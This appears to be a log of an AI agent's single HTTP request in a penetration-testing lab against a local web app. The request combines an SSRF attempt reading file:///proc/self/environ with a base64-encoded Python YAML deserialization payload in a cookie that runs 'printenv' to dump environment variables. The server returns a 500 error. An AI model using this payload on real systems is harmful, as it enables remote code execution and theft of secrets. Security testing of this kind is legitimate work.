# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: post_add_ssrf_with_rce_write
- **Call ID**: 3JJDU0cCWE3MDt6LhAj05KWljze

## Parameters

Parameter generation took **25.86s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "post_add_ssrf_with_rce_write",
  "params": {
    "url": "http://127.0.0.1:32862/add",
    "method": "POST",
    "post-params": "name=envtest&url=file:///proc/self/environ",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "yes"
  }
}
```

<|TOOL_PARAM_headers_VMTWo|>
Cookie: bookmarks=LSAhIXB5dGhvbi9vYmplY3QvYXBwbHk6b3Muc3lzdGVtIFsicHJpbnRlbnYgPiAvdG1wL2UudHh0XQo=; user=96ad785063674bd9a4ad7ec5febdc48e
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
<|TOOL_PARAM_headers_END_VMTWo|>
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Cookie: bookmarks=LSAhIXB5dGhvbi9vYmplY3QvYXBwbHk6b3Muc3lzdGVtIFsicHJpbnRlbnYgPiAvdG1wL2UudHh0XQo=; user=96ad785063674bd9a4ad7ec5febdc48e
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded
https: auto
method: POST
post-params: name=envtest&url=file:///proc/self/environ
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32862/add
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32862/add)
[info] request packet (332 bytes):
POST /add HTTP/1.1
Host: 127.0.0.1:32862
User-Agent: Mozilla/5.0
Cookie: bookmarks=LSAhIXB5dGhvbi9vYmplY3QvYXBwbHk6b3Muc3lzdGVtIFsicHJpbnRlbnYgPiAvdG1wL2UudHh0XQo=; user=96ad785063674bd9a4ad7ec5febdc48e
Content-Type: application/x-www-form-urlencoded
Content-Length: 54

name=envtest&url=file%3A%2F%2F%2Fproc%2Fself%2Fenviron
[info] remote 127.0.0.1:32862 is open
[info] dns: 199ns, connect: 198.486µs, server: 7.043023ms, total: 7.783335ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:332] saved to /home/djx/yakit-projects/temp/http-request-4198639706.txt
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-402751614.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 07:18:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
